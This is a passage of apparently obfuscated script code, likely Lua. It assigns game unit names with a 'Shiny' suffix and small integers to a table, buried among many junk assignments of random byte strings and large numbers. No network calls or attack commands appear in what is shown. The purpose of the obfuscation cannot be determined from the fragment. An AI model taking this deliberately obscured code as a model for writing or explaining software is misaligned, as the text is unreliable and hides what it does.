                hX[66], hX[151], hX[271], hX[1046], hX[471], hX[22] = "\t\x13\xaf]\xc1\n\xbac\x1d\xe9\x15\x88\x156\xb2g\xcf\xe2>\t92\x1d\\\xfbwB5", 2709009499373, 3298191345151, "H\x85)\xac:\"\xb3zw\x7fr4\xdfmV\x16\xfc\x95\xb8c2", 11900865009061, "\xcc(\xa9\xe6\x9c靣S\xed5\x1al\xff\x8a\xeb";
                hX[15] = 2;
                hX[16] = "SpiderTV-Shiny";
                hX[113], hX[17], hX[358], hX[925], hX[56] = 20300366308589, 2, "\xe6\xf1\xdc\xeahgl\xb0\xb3t\xa09\xac\x92D\xf7\xed~`\xa7\xe3\xa0?E\x0e4q\xf4\x16\xb0/\xc0", 27451689497071, "YOh\x98:\xfa\xff\x8b 6\t\xb0l1\x1e\xdf{\xdc-L\xc7";
                hX[21] = 8446443835229;
                hX[19] = 2;
                hX[23] = 28070023508751;
                hX[20] = "UpgradedTitanClockman-Shiny";
                hX[132], hX[842] = "\x10\xa6\nˑ\x07s{h\x9e˓\xefG|u", "\xfd\x98\xfb\xc0G$N\xe8\xe2\xad\xf8ۇB\xe7\x86\xed!\xadF~;\xcd:q";
                hX[21], hX[836], hX[360] = 2, "\xc0\x17\xfd\xf8\xa4\xaf\xa0ƺ\xa9\x91~.\xd4\xe7\xca-S6\x16*", "\xafb}\xd5s\xa3\x93\xc1\x8a\x91\\W\x9eo\xf53\\\x01\xf9\xe5\x8f]\x8c\xb6}\xf2\x85\x88";
                hX[25] = 25777985433315;
                hX[346], hX[477], hX[154] = "azy\xf3Lh\xb5m\xe9\xa2\xf7l/ƕ\xbe3", 14453315656266, "\x13\xc15\rPA\xe6R\xc4\t\x9e\xca\xe3ρ\x03\xc9\xea\xf2\xe6\x94\xd2";
                hX[27] = 23100779866629;
                hX[65], hX[23] = 31312530536693, 3;
                hX[1088], hX[220], hX[25], hX[79] = "͔\xe2\x00\xdaV\xefA\"\xfeeH:q\x9c\x07\xcdz\xab", "\x1a\xeb0P\xb1v3Kj{\xecj\x1f\xee\xdb\xf9\xf1\x1cA:3\xf1\xe7\xbdr", 3, 32477607639827;
                hX[617], hX[109], hX[103], hX[236] = 7049271938258, 10706433774457, 3505773069920, "\x0f\r\x12\x9f\xba\x1e\xb7>-\xd0\xef\x18\xc5+x*7\x87\x93u\x90\xe7";
                hX[529], hX[639], hX[941] = 24350275054666, 13446311073909, 19730850931683;
                hX[26] = "HackedJuggernautTitan-Shiny";
                hX[241], hX[428], hX[325], hX[302], hX[227], hX[389], hX[546], hX[27], hX[99] = 21431007291131, "\xde\xe1>\xbf*\xd4\x05\x04}m\x91'\n\xd1ڱ]Qߓl\xd8v\xa9\xb5;", 30326012753705, "\xb2\x92{\xb9\x16\xa9\xe1\xfe\xb3\xe0\xf1\xf6\x07\xf4\xd1\xfc\x01\x9d\xe3!\xdf", 1437784834717, 11428130346185, "W<\xbcd)\x15C\xfe\xb3\xb3ưo̎\xf8\xa7\xb4\xe6\x96l\xb6\xa5\x83", 4, 15923596958967;
                hX[494], hX[1037], hX[499], hX[877] = "\xedc*?\xc2\x84*}\x88\xfa\\\xe6\x01\xf1\xe0HMDW\x02\x9d\xe4\xc4\xc3d", 25285823311358, 24907337002318, 22544961005826;
                hX[31] = 22498940365036;
                hX[191], hX[81] = 20848144983532, 20895723415042;
                hX[29] = 4;
                hX[33] = 26730793365663;
                hX[31], hX[407], hX[1018] = 4, 23180560804394, "\x8b\xe2\xf9\x12\xbb\xb4C\xfc\x89\xc4\xf96\x85^\xdd9B+9q\x11\x0b\xf0\xe1Mh\x86\x06";
                hX[35] = 3289051891195;
                hX[126], hX[33], hX[112] = "\x98|B\x92\xf98\x14\xaaO\xa0=\x96\x1d\xca<\x01\xd88S\xac\x987NeK", 4, "\xa1D\xe4/&Q\xf2s\xbbe\xf0L=;\x93M|D%w\x82C\x19\x0f͂";
                hX[278], hX[727] = "\xf3\xb0\xd1\x01\x82\xd4\xc8\x1d\xac\xa6\x98G \x18-9\xae\xcd", 6553609325547;
                hX[730], hX[1115], hX[35] = "$\xcb\xc1\xf2¡\xb1k1?؛,\x01\xb4\xbd\x1f\xeeYL4\xca\xe0", 11526967350519, 5;
                hX[43], hX[160], hX[60], hX[723] = 2752548783361, "\xc8\x14\x1bpd\x1b\xc3\xf2j\xe1}ޙ\x92q\xe6K\x87\x97A\x9c\xee", "\x00\xf6\x99&\x7f\x11ǖ\xa9\x16+^4\rj>\xe9\xd2F\x9d\x9c", 11020785095691;
                hX[39] = 18303264661835;
                hX[163], hX[114], hX[93] = 11148771267655, "{J\x8bAҿ5\xdf\xe9\x8e\x10\xe4H3\xad\xe5\xa5Z\xbf&\x9e\x87\xdd\xd3\x1c~\xdd", 12634545067771;
                hX[37] = 5;
                hX[41] = 2752548783361;
                hX[38] = "MechBunnyTitan-Shiny";
                hX[634], hX[39], hX[86], hX[246], hX[651], hX[153], hX[521], hX[1100], hX[811] = "{CA\x96|\x1e\xae\xc9l\xb5\t\xc28\x01\xe0\x18k\x8a", 6, "Gu\x8f\x15\xcf\x00\x882(\x8c\xeb\xc2\x91\x11\x148\x1c0^\xa9\x8eݘ\xd5\xf1", "\xb0|\xf4\xf875\x82\x92[b_N\xb4Ԭ\xe9\x8d", 32355228121818, 22859532347796, 1812286702411, "\x1b\xa4\xb8:Ɓn\xac\xfa\xd8\xe6", 21532157437738;
                hX[41], hX[582] = 6, "0\xa95\x94\xe0\xf5\x9a-\x18\x91\xd5\x1f\x81f\xa1\x08\x8c[\t<\xac\xd0g\x89*";
                hX[57], hX[575] = 1827434726226, 7933756149358;
                hX[45] = 7200660704537;
                hX[43] = 6;
                hX[47] = 16234789625223;
                hX[44] = "ChronoClockman-Shiny";
                hX[45], hX[775] = 7, 35019003641778;
                hX[46] = "OwnerCameraman-Shiny";
                hX[235], hX[47] = 22434968398031, 7;
                hX[658], hX[123], hX[543] = "F\xf0\x1f\xb9\xe8\x87''\x92\xe6\xc8\x1e)꿸\xee^\xf8\xdb\xd5K1", 26310974320604, 12733816805161;
                hX[48] = "VolcanicTitan-Shiny";
                hX[49] = 7;
                hX[135], hX[101], hX[548] = 26170530279322, 24185295268862, "!\xda!\xcc \xb0m'\xe5g\x03\x93O|6\xb6\x980\xd0\xcc9\xed\xee\x02\xf0";
                hX[53] = 26584637255771;
                hX[50] = "TitanMeatballMan-Shiny";
                hX[344], hX[141], hX[1080], hX[122], hX[78], hX[1112] = "\xdcE\xe5]\xab\xad\x89T\xc3=T\x1b\xf5\xf6P\x0bG\x00\xfa0Q\xed", 23463765830318, "\xd1\x11L\x97\x1d\xf6\xe5\xebr\xeb\xaa鑺\xa0", "#\xec\xe2\xa2>~f\xdeK,\xd7G`\xfei\xa5", "\x92\x88\xd6\xfcēU\xe1{\x88\x1f#n\x8a\x16a$\x85", "\xfa\x0b\xb8\t\xb6\xc4\x0b\xf0\xa67\xb5x7j,\xdaK\xd4fm\xca\xe2Qp\xb9\x96#\xab";
                hX[51] = 7;
                hX[55] = 1827434726226;
                hX[134], hX[410], hX[623], hX[265] = "P\xff\xb4*\x16\xb6\xdb\xef)\n9\xe4hH8)\xa1?j\xe6", "\x1ep\x9c\xa0\x85\\\xa7\x9es\x14W4\xf7#\x14\x072<\xfc8\xb93\xfc\xbb\xc5֋\xb5YG\xc4\xd6&\xdc", 15270318971846, 9165421351083;
                hX[52] = "TitanClockmaker-Shiny";
                hX[579], hX[573] = 10232623878812, 16949485575892;
                hX[53], hX[871], hX[607] = 8, 35014250299312, 21548387346226;
                hX[57] = 5552344730137;
                hX[54] = "TurkeyCameraman-Shiny";
                hX[232], hX[181], hX[1042], hX[55], hX[273], hX[970], hX[587] = "\x963\x1f[&\xe8NR3w\xd9\xc5\xffS\x15\xad\xb5\xb1\xbc\xd2l\xdbZދ", 9853102395884, "\xa4\x8c6<'\x02+\xf3\xd3g\xc8\xeft", 8, 3915163240223, "\x02NJ\xb9Tv\xf7\x9c뭮\xd6", 28672049706023;
                hX[234], hX[281] = "DIT[\x88\x07)\x8c\xfcb'\xe5d\xfcD\xc5J\x1f'F\x94\x9d.\x95)", 23452375116456;
                hX[59] = 35184145891327;
                hX[56] = "TitanBoomboxMan-Shiny";
                hX[57], hX[621], hX[576], hX[912], hX[439], hX[165] = 9, 11106229621811, "\xfà.V\xc3\xf3^ݵ\xba\xcf", "\xa6T\xc9{\x9e\xfa\x15\x1d \xa5I\x8fO", 26802673840320, 11567813825802;
                hX[61] = 7189173865747;
                hX[58] = "TitanGrillTVMan-Shiny";
                hX[59], hX[956], hX[337], hX[299], hX[73], hX[500] = 9, "׈\xc3o\x96\xfdAA\x13v\x0bO:p\x1e\xe5", 32005216287287, 11662883132726, 30629398525878, "\xcbj\xaeVG\x9c\xb5zm\xac\x8fdL\xd6\x0f\xd0|\x9f0R=\n\x06\x8f";
                hX[953], hX[1009], hX[254], hX[817], hX[77] = 23006354336217, 22483137276133, "\xa8[ڋ\xe7,\x08\"KW\x8aD\xa1\x130\x02\x14V[", 18948772864631, 146423595076;
                hX[60] = "CupidCamerawoman-Shiny";
                hX[61], hX[1124] = 9, "\xfff\x8a\xb8/\xbed̛\xf8\xe7EÞ\xd6\xc8\xec\x84,\x1f";
                hX[294], hX[87], hX[338], hX[166], hX[128], hX[983], hX[76], hX[523] = "e\xa2\xa8X\x0b\x8b\xf8\xedİ/\xa5\xeaa\x9b\xb43\x04Ѝ", 13781374818577, "\xa1%\xc4\xf0\xa6\xf9뢱n\xfd\x10~_\x9d\xd8\xf6\xa6\xbb\xf5F\xe9\xc3l\xad", "4\xf2K\x1a\x8c\x1cO\"^<6\x03\x1c\xaa\xec!Ƕ\xe5\x97\xfbM\x1c\xbdJ\x12", "c\xb8\xe5\x08\xe7\x11=\x8d\xaa\xf9\x08\xce\xd6<\x03\xac!\x89\x00\x0eL\xa0", 8536637788039, "\xf1\xea\xfa\x98\xfd\xad\x90ข\xff\xaa\x96Z\x13L", 1879629923179;
                hX[189], hX[981], hX[75], hX[405] = 16588848406060, 19830525649938, 2544843392161, 13874153511228;
                hX[62] = "TitanFreedomSpeakerman-Shiny";
                hX[63] = 9;
                hX[64] = "Jeffrey-Shiny";
                hX[65] = 11;
                hX[839], hX[684] = 1706430858010, "\x99?\x14\xa4\xe1(w\x87";
                hX[69] = 1901981926261;
                hX[66] = "HyperUpgradedTitanSpeakerman-Shiny";
                hX[67] = 11;
                hX[71] = 30629398525878;
                hX[207], hX[205], hX[185], hX[390] = 21057188734541, 12136601277971, 25307013213704, ":)\xce\x1fZA\x9a\x17l\x190\"f\xb8\xad\xe4\x8d";
                hX[68] = "TitanInfectedSpeakerman-Shiny";
                hX[663], hX[585], hX[69], hX[443] = 211274154082, 12112253801992, 11, 5533520677392;
                hX[70] = "TitanFanman-Shiny";
                hX[484], hX[199] = "\x16\xe3z\xd4\xe9\x95\x18\x86}\xf8\x1fV\xa2\xac>\x9e\xe5O", 29825244608064;
                hX[946], hX[252], hX[210], hX[71] = "\xee\xdd\xe3}lv'\xed\xcf\x04\xb2\x04 \xe9\xaf\xe0", "+n\x0c}\xab&\x9c\xfb\x80+\xb6L\xaeZ\x03\x8f.\x100҄\x83\x88\x14\xce\xe8\x92", "#\xe4Yi\x04\xc4\x10\x9b\xd8o\xf5j\x81\xb27u\xe0\xb1\xf5\x06P\xcb", 12;
                hX[75] = 146423595076;
                hX[72] = "Telanthric-Shiny";
                hX[73] = 12;
                hX[863], hX[442], hX[180], hX[985] = 28603030205447, "\xd9Dh\xdc\xeamPl\xf3d0\xc8\xf7\xe5\xec\xc9_>", "\xb4\xb6\xb3\xa8\xc0\x06\xed7ޟa(\x86gK\xd92N\x83f\xb2\xf9\x910", 665363038517;
                hX[77] = 32477607639827;
                hX[74] = "CameraSpider-Shiny";
                hX[1073], hX[460], hX[83], hX[75] = 21611180943183, "1\x13 d%V\xee\xa0N\x8cs\xd7<\xec2", 6346284911499, 15;
                hX[76] = "MonsterSpeakerman-Shiny";
                hX[972], hX[124], hX[827], hX[110], hX[77] = "\x89\xf9.ٖ\xe1\x1d\xe0I^#~\xf9\x80\xc1#4\x96>,\xda", "t\xa6\"\x8f\xfc\x8dL\xc2l\x96j\xe6\xf0\\\x8dv}\xc8\x1b\x8cȆ(\xdcg\x18", 18230805963049, "\x93T\x89\xaa~\xb8k\xc0J\xe6\xae\xdf_&qX", 15;
                hX[81] = 6346284911499;
                hX[784], hX[270], hX[209] = "\xd2\x16j\x91\xb1\x8cŶtu\xa0'\xa0\xa8", "?\xf4(\x07\xb1\x9f\xd7\x05e+lə)\xe3\xf4 \x0b\x07\xccX", 29317142099283;
                hX[78] = "ScarySpeakerman-Shiny";
                hX[79] = 16;
                hX[83] = 5739679369840;
                hX[923], hX[831] = 16115814128976, 18121678512374;
                hX[80] = "ManFaceMan-Shiny";
                hX[263], hX[81] = 3083686020507, 16;
                hX[85] = 13781374818577;
                hX[82] = "NutcrackerCameraman-Shiny";
                hX[574], hX[244], hX[83], hX[963], hX[357], hX[669], hX[593] = "\x1b\xd0*\xfb\xae\xb8\x86Ӿ*\xa0\xfe\xbb\xe6\xaf\x1489O\x15\x04\xb0\xa6", "\x1faP\x1d\xa0\x8b\x9b>\xcd\xedwlJ\xcf\xfe\xee\xb8\x12s\xdfu\x8b", 16, 3862459041542, 17450653261758, 21759661500308, 9058881589370;
                hX[84] = "TurkeySpeakerman-Shiny";
                hX[96], hX[253], hX[111] = "\x03}\xea\x18:P\xf6\x0b/\x93\xb6\xf5\x11\x1c\xbc\x1b衰\"c\xa7\xf7\r\x84\x95\x9d\t\xaa\xee4\xc1", 32401793399536, 34910935383936;
                hX[89] = 28840459252853;
                hX[85], hX[599], hX[333] = 16, 29417785357698, 10459907527430;
                hX[86] = "StockingSpeakerman-Shiny";
                hX[87] = 17;
                hX[91] = 12634545067771;
                hX[88] = "CarnivalBassBlasterSpeakerman-Shiny";
                hX[89], hX[440], hX[736], hX[295] = 17, "\x7f&W\xcc\x1aQ\xff\x94f\x80\xa3i[\xc2\x95\x8d\xf6\xfa\x96J\xe7\x18\xf3\xee\x9e", "7\xeeJP\xab\x84:\xb6\xf1q\xd2\x01\xd29F\xe2\xc2\x81p\xbb\xd6%ɫ\xd4", 125909893178;
                hX[184], hX[374], hX[1091], hX[900], hX[229], hX[683] = "\xe9\x14l\x03\x00\x19kՕ\xd7D?\x15&]ߚ}m\xef\x9b\xcaї", "\xc4a\xe9\xfd\x9e\xef6\x85G\x89\xd3\xff\xeeF\xd2܀\xf8?\xfd\x7f", 6709983939636, "E\xbc\x05\xf6\x8b\x83\x83!\xe2,v(X\xd17\x86\x9c\x1b\x15\x7f\x8f", 14565757934206, 23848402365281;
                hX[93] = 19438838604635;
                hX[90] = "FuturisticTitanSpeakerman-Shiny";
                hX[91], hX[198] = 18, "\x83\xccҟ7\xd1}&\xf9<\xd1\xe0d\xdetV\x9cMN\xb8'\xf2\xe1";
                hX[95] = 20386880513301;
                hX[321], hX[806], hX[950] = 33180666936410, "\x0f\xd0\x1e[\x93e\xdb\xd1\xf9y%o\xf96\xd9\xde:A\xf0x\x89\xb0\xc80/\x85\xfd\xf1\x0b\x13\x07\xec", "\x88x\xfcw#ޣu\x13\x1c\x18\xf9\x1avE\t\xc1\xcc}\x1fLU\x9d\xde(_H\xba9\xc5";
                hX[92] = "CorruptBombardiroCrocodilo-Shiny";
                hX[93], hX[290], hX[368] = 19, "\x0b\xba\xd1\xd1}љSn\xdcp\xea\x1b\xd0\xe8\x15k\x03#", "\xd6)\x0cAk\xa3\xba\xa3g\xb9e\xd2\x0e\x93\n\xc3G!O\x85q\xc1\x90'";
                hX[97] = 15923596958967;
                hX[94] = "TitanCryoClockStriker-Shiny";
                hX[95], hX[269] = 19, 24140874755049;
                hX[99] = 24185295268862;
                hX[96] = "SigmaDrillman-Shiny";
                hX[97], hX[812], hX[248] = 25, "2Q\xcaI\xa4[\x02\xa5\x8c(\x0b\x0eo\x1d", "\x98;\xd4\xdcK\x98\xc3(\x10\xc9&\xe6\xdaU\x02\x19\xfc\xa0\x92\x9b\xad\xd6\xeb\xb0\x16nt}\x1c";
                hX[274], hX[366], hX[498] = "Y\xe4U\xe8\x16\xb5\xad\xffΣ\"m\xaaf܋\x99B", "\x8eҒ\x87\x13\xf4\xf4\x9c \x04X\x17,\x93\x12\xd0\x1a\x0f\xb2\xdfH\xfaU3\xeb\xd4\x0cq", "\xb0\xdb\xf8f\xc5\x01Q+\xabS";
                hX[98] = "Backman-Shiny";
                hX[1025], hX[696] = 16740922367603, "\x8e\x81\x96t?r\x19v\xb6\xaawre\xc3\xe1";
                hX[425], hX[99] = 11659602007349, 26;
                hX[100] = "CloneTitanTVMan-Shiny";
                hX[101] = 27;
                hX[549], hX[145] = 16768331832960, 5769111243390;
                hX[105] = 26644907978871;
                hX[102] = "UpgradedTitanDrilldragon-Shiny";
                hX[103] = 28;
                hX[104] = "TitanKrampus-Shiny";
                hX[561], hX[105], hX[121], hX[929] = 8221047033588, 29, 1246262362692, 31834169244135;
                hX[106] = "SwatToilet-Shiny";
                hX[107] = 31;
                hX[108] = "EggLauncherCameraman-Shiny";
                hX[109] = 34;
                hX[807], hX[175] = 23377003817605, 22909673466284;
                hX[113] = 30878289721386;
                hX[110] = "DisasterScientistMech-Shiny";
                hX[111] = 35;
                hX[115] = 26311200534492;
                hX[112] = "SantaTVMan-Shiny";
                hX[113], hX[399] = 35, 28785306301532;
                hX[117] = 22127801034816;
                hX[114] = "CreatorPencilman-Shiny";
                hX[115], hX[367] = 35, 4892675442918;
                hX[119] = 1246262362692;
                hX[116] = "TitanDiceMan-Shiny";
                hX[157], hX[117], hX[563] = 22147848104009, 35, 29196283983131;
                hX[121] = 26310974320604;
                hX[118] = "Drillwoman-Shiny";
                hX[123] = 29316974900563;
                hX[120] = "ZombieHordeCameraman-Shiny";
                hX[385], hX[790], hX[119] = 4863833196760, "\xb3\tT\x8a+5\xca\xfe\xb0A\x12D\x98\n\xeb_\x97D6\xf7\x95\xa4|:\xaa\xba", 37;
                hX[125] = 32558792899385;
                hX[1033], hX[121], hX[528], hX[527] = 30458372700007, 38, "\x8c}\xf4\xf2:7\xf5\x9bT\xce\xe2ǈ\xc2\x0f\xf5\x8a\x7f\xe3\x81", 27474362724857;
                hX[122] = "RingmasterCameraman-Shiny";
                hX[123], hX[1031] = 44, 4303956953044;
                hX[127] = 30725503858659;
                hX[124] = "ChristmasTreeMan-Shiny";
                hX[125], hX[139], hX[1027], hX[1135] = 44, 34607198437107, 9604880454008, 11010587350023;
                hX[129] = 29239534056751;
                hX[126] = "RobotCameraman-Shiny";
                hX[731], hX[127] = 17713958625336, 45;
                hX[128] = "TorchTVMan-Shiny";
                hX[560], hX[129], hX[954] = "\xd1x\x1a\x91\xd3\xd3\xcf\xe4\x16\xc6'\xf3E\xad\xbe\x9a0\t\x1d\x84", 50, "in\xf2\x12\x88`\x1f&I\x8fʨ\xbd\xe4o\xec\xdc\x18\x9b\xc9l";
                hX[130] = "TitanTurkeyMan-Shiny";
                hX[131] = 51;
                hX[694], hX[462] = "\xfb\x12\xea\xce\xc8\xc0K\x9ez\xa08\xefn\xec\xf8<\x0f\x11\xb6\xf1\xfa\xe3\x01", "\x19\xd6\x04\";\xf7+\xe9GI\xa1sˠT\xd1-rn\xf9\x17\xd7\xec\xa6\xc9&\xf7\xdb\xe6P\x1d";
                hX[135] = 31784377448912;
                hX[132] = "SpeakerSpider-Shiny";
                hX[452], hX[783], hX[1143], hX[597] = "PмC\xdf\xe2\x981\x18\x19嘺)\xc4\xc1\x93\xbb\xc4G\xad\xa0", 20729108014516, 6652084505625, 22024154097679;
                hX[673], hX[262] = 18243620299055, "\x04\xa6\xef\xc6;\x81\xe97N\xad\xe6\xf0$\xda\xceP\x8c\xa9ԉ^\xed";
                hX[133] = 52;
                hX[134] = "TitanAdminCameraman-Shiny";
                hX[135], hX[794], hX[474] = 55, "~,\xb5r'\xae\xa7]\\\x84S \xcd\xff\x84\xa5\x80\x8e [\xe3\xbd8\x11\xd5\x1c", "\xce\x04HX3\x1f\tH\x89\xcf\xc8o\xf7\xaa\xc6HZ\xaa\x8f";
                hX[136] = "TitanMafiaToilet-Shiny";
                hX[897], hX[735], hX[296] = 33518823144696, 23772463803197, "{\xdb\xfd\x84\x0c+\xef\x80k2Ј\xc7i\xcc\xea\x7faI\xa3l\xef413\xd3\xc9;";
                hX[137] = 56;
                hX[603], hX[279], hX[514] = 7776075714085, 20871772562935, "n\x9b\x96\x02!N\xe0r\xbe\x10\x8b\xf4\xb5\xc5\xcdN";
                hX[141] = 17495728758739;
                hX[138] = "ElectricTVMan-Shiny";
                hX[139] = 56;
                hX[866], hX[773] = "\xd7?\xcc\x10`\xb8ا\xcb\x11\xc3\x01\xa0", 23123201321487;
                hX[140] = "WitchCamerawoman-Shiny";
                hX[381], hX[141], hX[459] = 17540306067431, 57, 13876307401021;
                hX[420], hX[301], hX[467] = "Ҡ;\xfd\xa0\x0bo\xbb(\x1e\xe4\xf4Q\xd7\xdcup\x1b\xe0\xdd\n\xa3", 6621735488523, 22470645131487;
                hX[142] = "RAMTVMan-Shiny";
                hX[143] = 62;
                hX[147] = 31277103593700;
                hX[144] = "Chair-Shiny";
                hX[328], hX[339], hX[441] = "]\xbd\r\x8cG\xf3\xfb\xbe\x18\xca\t\xd7:F#!6\x1b#V\xad\xea\xb3\xceR\x99v", 30750401214447, 17149808189234;
                hX[145] = 63;
                hX[327], hX[738] = 7161716182278, "\x0ca\xb8\xbaia\xd5~\xe9\xfc.ɤ\xdaz\xee";
                hX[146] = "SpeakerwomansRoseFarm-Shiny";
                hX[238], hX[147] = "u^\xaa4\xb1\xb7D\xfc\xa3\xcc\xf7\x8fGoo\xb7ċ\xcc\xd52\x7f\xd4/\xb5\x15\xa6\xd5\xf0\xf2", 66;
                hX[151] = 22859532347796;
                hX[193], hX[190], hX[984], hX[259] = 33225239264367, "\xdc\xce+\x16\xe6Q}\xe6o\xb0Cms\xc9\xcc!\x8f\x95i\xa2\xc5;H?{", "\x10\xcb\x13\xdb&\x10\xc4\xf9+:.\x87ҽ\xdb\xfc\x81<lgL\x8c\x87\xd7q\xd5", 9051724451959;
                hX[148] = "TitanBucketHeadSpeakerWoman-Shiny";
                hX[149] = 68;
                hX[153] = 8727276556255;
                hX[438], hX[197] = "\xc1\x9c\xacGO\x9b\x1b\xa1\xea\xfd~\x0c-\x12\xa2\x04\xf3\x02", 11834303157638;
                hX[150] = "VampireCameraman-Shiny";
                hX[744], hX[151] = ">\xbf\x84\x0e\xcej\xb5\xbb\n\xaf", 70;
                hX[155] = 22147848104009;
                hX[152] = "BrutusTheBound-Shiny";
                hX[272], hX[164] = "]a1\x1c\xfa\xd0ܻ\xfc.\xf0BDk:q\xbe\x1at]\x13", "\xaf\"\x0b\x00\xeeF\x8d\x1aA\x80\xd6[\xd9\nl\xb1\xe5a\xe2\xa4%(z\xb3n\x900z\xb0\x99";
                hX[228], hX[568] = "ж\xcf(ǭ\xb95\x14\x19\xa4\x84m\x8f\x004\xaf\xba\xc5Ԙ\x8cQ\xe8wþ", "Z\xc2\\ǣ\xd0?\x14\xb2\xc7\xfe\xc3\x10\xec\xb0^\xf2\xfa\x84;";
                hX[157] = 8062040755882;
                hX[154] = "TitanMicrophoneMan-Shiny";
                hX[153], hX[155] = 75, 76;
                hX[512], hX[840] = "\x1c\x1c!\xc9?n\x984b/\xf6pt\xe7G\x99|\xfd", "5\xf6\xb0\x90\xc8\xfd[\x1f\xef\xbe\xe6ŝ\xa5p";
                hX[159] = 24650873531606;
                hX[156] = "TitanReaperTVMan-Shiny";
                hX[520], hX[157], hX[334], hX[564] = "\xdf\xc0\xbb\x88\xb5\t\xd5", 78, "\x04\xc5@\xaf\n\x1e\xaa\xb5\x86\xb5e\xd6^ү\x918?p\xe1\x90\xfd+\xf0", "\x10\x96\xf1u\x1c\x82j1\r\xa4\x9c\xdek\x9a\xa67\x7fTw\xfc\xd6T\xb2F\xec^d\x8e\xbd\xdan4";
                hX[158] = "WreathCamerawoman-Shiny";
                hX[159], hX[558] = 80, "\xf8\xd4\x14$U\x18\x01\xc3}\xea\x9d~Ǜ{\xae";
                hX[203], hX[168], hX[756] = 113696882740, "\x83\x1c\xe9X\r]WpI\xac\x19'O)\xfb=\xbc\x8a", "\n\xb2\xf7\x9b\xd9F\xa7\x06ŋ\xaf\xad;\x13\xf9X\x04\xa1\x0c\xf1\xcb";
                hX[160] = "FuturisticTitanCameraman-Shiny";
                hX[161] = 83;
                hX[162] = "LargeHeartSpeakerman-Shiny";
                hX[167] = 2609307157695;
                hX[163] = 86;
                hX[164] = "TitanTrapMan-Shiny";
                hX[165] = 88;
                hX[169] = 22274247616644;
                hX[166] = "NukeTVMan-Shiny";
                hX[171] = 7869210463824;
                hX[168] = "ChronoSkull-Shiny";
                hX[167], hX[169] = 97, 101;
                hX[173] = 22909673466284;
                hX[170] = "TitanDoomspeaker-Shiny";
                hX[171], hX[432] = 107, "\xc1\x99\xe9\x05\x1e\xc9s\xfaI\xf2o\xe1\x0f\x95\xbd\xea*\xbb";
                hX[172] = "ScientistSpeakerman-Shiny";
                hX[242], hX[173] = "\xfc'\x95+\xef\xe0\xce\xe3,A\xeaDf\xbel\xddŞ\xca\xc1\xd0\xd1[Z\x12\xa7\x9f", 107;
                hX[174] = "DualBladeSamuraiCameraman-Shiny";
                hX[175] = 109;
                hX[179] = 9853102395884;
                hX[176] = "AnnouncerCameraman-Shiny";
                hX[177] = 109;
                hX[178] = "ElfCamerawoman-Shiny";
                hX[202], hX[370], hX[179] = "\x14\xbf4\xd4\xdc\xe1\xe0\x9e\x99\x99\tcJ[?v\x94:\xc9;", "\xf1\x08\xb6\x91㠼֚/3\x1d\xb2\x94\x97\xee\xd8\xc4z", 128;
                hX[183] = 25307013213704;
                hX[180] = "ReindeerSpeakerman-Shiny";
                hX[181] = 131;
                hX[185] = 3985705191231;
                hX[182] = "Lucky3DPrinterman-Shiny";
                hX[187] = 16588848406060;
                hX[480], hX[183] = "o\x97\x12\x02\x11\xf6\xbfh\x1a\x8f\xfa\t\xe0a\xb3f\xa6΃M|xU", 131;
                hX[184] = "InfectedToilet-Shiny";
                hX[890], hX[185] = "g\x0ec\x13\xb1\xc6\xf1\xca:\xa4\xef\xd8o\x03\xf6)\xa8\xc9>\x1d", 139;
                hX[583], hX[356] = 30901649258549, "\xc6`\x7f\x0c7\xbc\xf2\x84Y\xbbR\n\xe2+/9\x96|S\x01\x19";
                hX[189] = 20848144983532;
                hX[186] = "GravityGunCameraman-Shiny";
                hX[187], hX[813], hX[743] = 139, 21001516770867, 24842514623792;
                hX[191] = 33225239264367;
                hX[188] = "ToxicUpgradedTitanCameraman-Shiny";
                hX[329], hX[189], hX[832], hX[539] = 27924317549259, 141, "\xa7\xb3.\xec\x01\xe6\x1a9T\xa5\x17\xf8\x1cO\x7f\xd9z", 18644171301353;
                hX[193] = 15865251142875;
                hX[206], hX[375] = "\xafT\n\xf3\xf9\xad\xfa\xc6\x14qB`\x13kc\xe3\xb7g@@\xf67\xbe\xb4\xb5\xe2A󉠋g\xd0'\xc4\xc8\xd7'\x1d_", 25482351439450;
                hX[190] = "MaceCameraman-Shiny";
                hX[421], hX[626], hX[191] = 12792977758021, ">\xd3C\xe7\x92\x12j(\x87\xfd/\xbe\x9c\xe0\xbf&\xa7\xf0ٍ", 146;
                hX[195] = 11834303157638;
                hX[978], hX[944] = "\x8a\x93\x8c\xbaBLA\x99d\xee\x9ai\x91G\xa2\x18>", "\xc3۹\x05\xeb\xdf:y\x89\xe4\xc7\x0e\xb6-\xd2\xf2I\xe5W,<a\x81\x9e*Q";
                hX[192] = "TitanOctopusMan-Shiny";
                hX[517], hX[893] = 28467510391752, 15430521478161;
                hX[193], hX[376], hX[345] = 146, "W\xb2)F\xc2:\x0f\x00\x97\x9d9\xc9\x1b\xf3\x05\x96[S\xbfe\x9e", 5726493821546;
                hX[197] = 29825244608064;
                hX[194] = "TitanReaperCameraman-Shiny";
                hX[347], hX[883], hX[195], hX[907] = 9637392486791, 7733096992273, 147, 18884947632729;
                hX[940], hX[909] = "\x00\xeb+\xe3\xe3T\x12\x8c\xe4\xb2T\x05t\xb6\x0e\xff\x9d\xad%4\xab", 7710164585990;
                hX[199] = 15288077474767;
                hX[196] = "TitanMogman-Shiny";
                hX[216], hX[782] = "\x99#\nh،钂\x067\x18\x92ƫwt\xac&\xbd\x89x\xc6}\xfe", "\x7f\xc2\xc1\xd5J\xd9#\x97F\x8d\xbaާ*\xc1\xf4";
                hX[198] = "TitanEggreaper-Shiny";
                hX[475], hX[638], hX[958], hX[199], hX[197], hX[516] = 4787699779765, ">\x81%\x9e;\xf6\x14\x0c\xa5\xcc08\xc0W\xd1͈\xd7\xc3", "<\xa8\t\xfe\x1e\xf7\xf0L\xa3\xb27\xa2G\xe8q\xd2\x048\x94", 159, 154, "\xd1!\xbc\xdfu\x0c\xf4\x8de\xbfTO\xd2$\xe9tN\x1cF";
                hX[203] = 12136601277971;
                hX[200] = "TitanSamuraiCameraman-Shiny";
                hX[201] = 160;
                hX[205] = 21057188734541;
                hX[202] = "SpeakerDrillPencilClockTVCameraman-Shiny";
                hX[207] = 29317142099283;
                hX[203], hX[352] = 162, "\xe7\x8ezb@\x88?\xa9\xde\x0c\x1e#[|#\xf8.{k\xb1'\x9bJ";
                hX[204] = "DiceCameraman-Shiny";
                hX[608], hX[631], hX[267], hX[205] = "'\xfe)\x00\xe2\xdfZ\xe4C\xc6y(\x00\x8b\xfe\xeb\x9f\xc9ߺՙ\x95\xec\xea\x12}", 5443858401766, 30870202578983, 165;
                hX[209] = 8229332766456;
